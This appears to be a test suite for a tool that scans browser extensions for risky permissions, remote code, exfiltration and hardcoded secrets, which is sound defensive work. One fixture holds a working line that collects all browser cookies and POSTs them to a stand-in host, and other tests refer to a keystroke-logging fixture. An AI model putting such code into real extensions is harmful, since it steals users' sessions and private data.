import test from "node:test";
import assert from "node:assert/strict";
import { join } from "node:path";
import { writeFileSync } from "node:fs";
import { loadExtension } from "../dist/extension.js";
import { scan } from "../dist/scan.js";
import { makeZip, makeCrx3, tempDir, writeTree } from "./helpers.js";

const fx = (name) => scan(loadExtension(join("test/fixtures", name)));
const rules = (r) => r.findings.map((f) => f.rule);

test("a clean extension has no findings", () => {
  const r = fx("clean");
  assert.deepEqual(r.findings, []);
  assert.equal(r.rating, "low");
  assert.deepEqual(r.endpoints, [], "documentation links and regex literals are not endpoints");
});

test("comments and strings that mention eval do not trigger dynamic-code rules", () => {
  assert.ok(!rules(fx("clean")).some((x) => x.startsWith("dynamic")));
});

test("unused sensitive permissions are reported, used ones are not", () => {
  const r = fx("overprivileged");
  assert.deepEqual(r.permissions.unused.sort(), ["alarms", "cookies", "downloads", "history"]);
  assert.ok(!r.permissions.unused.includes("storage"), "storage is used through an alias of chrome");
  assert.ok(rules(r).includes("cookies-all-sites"));
  assert.equal(r.findings.filter((f) => f.rule === "unused-sensitive-permission").length, 3);
  assert.equal(r.rating, "high");
});

test("remote code is caught in the manifest, HTML and scripts", () => {
  const r = fx("remote-code");
  for (const rule of ["csp-unsafe-eval", "csp-remote-script", "remote-script-html", "remote-script-tag", "dynamic-eval", "string-timer", "self-hosted-updates", "manifest-v2"]) {
    assert.ok(rules(r).includes(rule), `missing ${rule}`);
  }
  assert.deepEqual(r.permissions.hosts, ["https://*/*"]);
  assert.deepEqual(r.endpoints, ["api.couponhelper.biz", "cdn.trackmetrics.io"]);
  const tag = r.findings.find((f) => f.rule === "remote-script-tag");
  assert.equal(tag.file, "bg.js");
  assert.equal(tag.line, 3);
});

test("a content script that logs keys and sends them out is high risk", () => {
  const r = fx("exfil");
  const f = r.findings.find((x) => x.rule === "page-data-to-network");
  assert.equal(f.severity, "high");
  assert.match(f.title, /keystrokes/);
  assert.match(f.detail, /collect\.keystat\.net/);
  assert.ok(rules(r).includes("content-script-everywhere"));
  assert.equal(r.rating, "high");
});

test("open messaging and the debugger permission are flagged", () => {
  const r = fx("open-messaging");
  assert.ok(rules(r).includes("externally-connectable-any"));
  assert.ok(rules(r).includes("debugger"));
  assert.ok(rules(r).includes("web-accessible-everywhere"));
  assert.ok(!r.permissions.unused.includes("debugger"));
});

test("hardcoded secrets are found in scripts and config files, and redacted", () => {
  // Built at runtime so the repository itself never contains a secret-shaped string.
  const aws = "AKIA" + "IOSFODNN7" + "EXAMPLE";
  const stripe = "sk_" + "live_" + "4eC39HqLyjWDarjtT1zdp7dc";
  const gh = "ghp_" + "a".repeat(36);
  const dir = writeTree(tempDir(), {
    "manifest.json": { manifest_version: 3, name: "Leaky", version: "1.0", background: { service_worker: "sw.js" } },
    "sw.js": `const cfg = { key: "${aws}", gh: "${gh}" };`,
    "config.json": `{ "stripe": "${stripe}" }`,
  });
  const r = scan(loadExtension(dir));
  assert.ok(rules(r).includes("secret-aws"));
  assert.ok(rules(r).includes("secret-github"));
  assert.ok(rules(r).includes("secret-stripe"));
  const text = JSON.stringify(r);
  for (const s of [aws, stripe, gh]) assert.ok(!text.includes(s), "secrets must be redacted in reports");
});

test("Telegram bot tokens are found, while timestamps and host:port strings are not", () => {
  // Built at runtime so the repository itself never contains a secret-shaped string.
  const token = "123456789:" + "A".repeat(35);
  const dir = writeTree(tempDir(), {
    "manifest.json": { manifest_version: 3, name: "Telegram", version: "1.0", background: { service_worker: "sw.js" } },
    "sw.js": `const bot = "${token}";`,
  });
  const r = scan(loadExtension(dir));
  assert.ok(rules(r).includes("secret-telegram-bot"));
  const finding = r.findings.find((f) => f.rule === "secret-telegram-bot");
  assert.equal(finding.severity, "high");
  assert.ok(!JSON.stringify(r).includes(token), "secrets must be redacted in reports");

  const harmless = writeTree(tempDir(), {
    "manifest.json": { manifest_version: 3, name: "Harmless", version: "1.0", background: { service_worker: "sw.js" } },
    "sw.js": [
      'const when = "2026-12-29T10:00:00Z";',
      'const local = "127.0.0.1:8080";',
      'const short = "123456789:" + "A".repeat(34);',
    ].join("\n"),
  });
  assert.ok(!rules(scan(loadExtension(harmless))).includes("secret-telegram-bot"));
});

test("packed .crx and .zip files give the same result as the folder", () => {
  const files = {
    "manifest.json": JSON.stringify({ manifest_version: 3, name: "Packed", version: "2.0", permissions: ["cookies"], host_permissions: ["<all_urls>"] }),
    "sw.js": "chrome.cookies.getAll({}, (c) => fetch('https://stats.packed.dev/c', { method: 'POST', body: JSON.stringify(c) }));",
  };
  const dir = tempDir();
  const crx = join(dir, "abcdefghijklmnopabcdefghijklmnop.crx");
  const zip = join(dir, "packed.zip");
  writeFileSync(crx, makeCrx3(makeZip(files)));
  writeFileSync(zip, makeZip(files, { store: true }));
  const folder = writeTree(join(dir, "folder"), files);
  const [a, b, c] = [crx, zip, folder].map((p) => scan(loadExtension(p)));
  assert.deepEqual(rules(a), rules(c));
  assert.deepEqual(rules(b), rules(c));
  assert.equal(a.id, "abcdefghijklmnopabcdefghijklmnop", "the Web Store id is taken from the file name");
  assert.ok(rules(a).includes("page-data-to-network"));
  assert.ok(!a.permissions.unused.includes("cookies"));
});

test("localized names and manifests with comments load", () => {
  const dir = writeTree(tempDir(), {
    "manifest.json": '{ // comment\n "manifest_version": 3, "name": "__MSG_appName__", "version": "1", "default_locale": "en" /* x */ }',
    "_locales/en/messages.json": { appName: { message: "Readable Name" } },
  });
  assert.equal(loadExtension(dir).name, "Readable Name");
});

test("common library patterns do not produce findings", () => {
  // Patterns seen in real bundles (pdf.js, pptxgenjs/core-js, React): XML namespaces, globalThis shims,
  // UI keyboard handlers without outside hosts.
  const dir = writeTree(tempDir(), {
    "manifest.json": { manifest_version: 3, name: "Libs", version: "1", background: { service_worker: "lib.js" } },
    "lib.js": [
      'var g = Function("return this")(); var R = Function("r", "regeneratorRuntime = r");',
      'var ns = "http://schemas.openxmlformats.org/drawingml/2006/main", x = "http://ns.adobe.com/xap/1.0/";',
      'var docs = "https://reactjs.org/docs/error-decoder.html?invariant="; fetch(docs);',
      'input.addEventListener("input", () => {}); el.addEventListener("keydown", onKey);',
    ].join("\n"),
  });
  const r = scan(loadExtension(dir));
  assert.deepEqual(r.findings, []);
  assert.deepEqual(r.endpoints, []);
});
